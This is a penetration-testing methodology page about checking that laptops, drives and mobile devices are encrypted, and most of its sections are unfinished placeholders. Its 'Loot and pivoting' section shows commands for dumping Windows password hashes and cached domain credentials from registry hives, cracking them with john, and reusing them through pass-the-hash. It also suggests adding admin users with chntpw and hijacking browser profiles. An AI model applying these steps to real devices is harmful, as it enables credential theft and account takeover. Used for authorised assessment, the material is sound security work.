# Review end point support encryption

Assert that end point supports are well encrypted.  

## Scope
This include:
* Hard drive for workstation, laptop, ...
* External hard drive, usb key, SD cards, ...
* Roaming assets: smartphones, sales laptops, ...

Encryption should cover the entire Operating System and the data.

## Assessment
### Linux
```diff
- Contribution needed
```
### Windows
Mount Windows hard drive from a Live OS or with a external hard drive plug.  
In modern distributions, the OS is not actually closed at shutdown and the hard drive can refuse to be mounted. Workaround consists to perform fsck on this hard drive:  
```diff
- Contribution needed
```
### Mac OS
```diff
- Contribution needed
```
### iOS
```diff
- Contribution needed
```
### Android
```diff
- Contribution needed
```

## Loot and pivoting
### Windows
* Gather local and domain cached hashes with (https://github.com/Neohapsis/creddump7):
```
# ./pwdump.py (for local hashes)
usage: ./pwdump.py <system hive> <SAM hive>

# ./lsadump.py (for dumping lsa secret)
usage: ./lsadump.py <system hive> <security hive> <true(vista/7)/false(XP)>

# ./cachedump.py (for domain cached hashes)
usage: ./cachedump.py <system hive> <security hive> <true(vista/7)/false(XP)>

# ./cachedump.py /mnt/win/Windows/System32/config/SYSTEM /mnt/win/Windows/System32/config/SECURITY true |tee hashes
nharpsis:6b29dfa157face3f3d8db489aec5cc12:acme:acme.local
god:25bd785b8ff1b7fa3a9b9e069a5e7de7:acme:acme.local
```
  * Reuse local hashes through PTH technique with `psexec`, `crackmapexec`, ...   
  * Break the domain cached hashes with `john` or `hashcat`:
```
# john --format=mscash2 --wordlist=/usr/share/wordlists/rockyou.txt hashes
```
* Modify SAM with `chntpw` to create new admin user or modify existing ones (enable, disable, blank password)  
* Extract browser entire profile and reinject it in another instance under your control to browse as the victim (with its cookies, passwords, ...)  
https://support.mozilla.org/en-US/kb/back-and-restore-information-firefox-profiles  
https://hellboundbloggers.com/backup-restore-google-chrome-profile/50609/  
* Extract saved Wifi passphrase
``` diff
- Contribution needed
```


## Criticality
Considering a reasonable occurrence of one lost/theft every two years for medium sized enterprises, non encrypted devices criticality is defined as:
* Critical for roaming devices
* High for local devices in a sensitive network (banking, defense, ...)
* Medium for local devices in an usual network

## Fix
```diff
- Contribution needed
```

## Resources
```diff
- Contribution needed
```